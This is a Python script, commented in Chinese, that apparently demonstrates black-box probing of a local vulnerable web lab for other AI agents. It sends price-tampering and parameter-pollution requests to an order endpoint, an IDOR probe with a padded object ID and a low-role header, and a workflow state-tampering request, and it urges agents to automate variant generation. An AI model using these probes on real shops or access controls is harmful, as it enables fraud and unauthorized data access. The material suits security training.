"""给其他AI的黑盒探测示例 - 不直接给payload，而是演示如何探测
其他AI应自行实现 variant 生成与反馈循环。
"""
import urllib.parse, urllib.request, urllib.error, json, time

TARGET = "http://127.0.0.1:8082"

def post(path, data, headers=None):
    url = TARGET + path
    h = headers or {}
    h["Content-Type"] = "application/x-www-form-urlencoded"
    req = urllib.request.Request(url, data=data.encode(), headers=h)
    try:
        with urllib.request.urlopen(req, timeout=3) as r:
            return r.status, json.loads(r.read())
    except Exception as e:
        try: return e.code, json.loads(e.read())
        except: return 0, {"error": str(e)}

def get(path, headers=None):
    req = urllib.request.Request(TARGET+path, headers=headers or {})
    try:
        with urllib.request.urlopen(req, timeout=3) as r:
            return r.status, json.loads(r.read())
    except urllib.error.HTTPError as e:
        return e.code, json.loads(e.read().decode(errors="replace"))

# Demo: AI应做 1) baseline 2) 变异 3) 对比 marker
print("=== Lab1 黑盒探测流程 ===")
post("/reset","")
s,j = post("/lab/1/order","price=10000&quantity=1")
print("baseline", j)
s,j = post("/lab/1/order","price=0&quantity=1")
print("naive tamper (应被拦截)", j)
s,j = post("/lab/1/order","price=10000.00&quantity=1")
print("variant 浮点", j)
s,j = post("/lab/1/order","price=10000&price=1&quantity=1")
print("variant 参数污染", j)

print("\n=== Lab3 IDOR ===")
post("/reset","")
s,j = get("/lab/3/item?object_id=2", {"X-Lab-Role":"low"})
print("baseline low->2", j)
s,j = get("/lab/3/item?object_id=02", {"X-Lab-Role":"low"})
print("variant 02", j)

print("\n=== Lab4 Workflow ===")
post("/reset","")
s,j = post("/lab/4/workflow","action=approve&state=draft")
print("naive approve draft", j)
# 先创建订单再篡改
s,j = post("/lab/4/workflow","action=approve&state=reviewed")
print("variant state tamper", j)
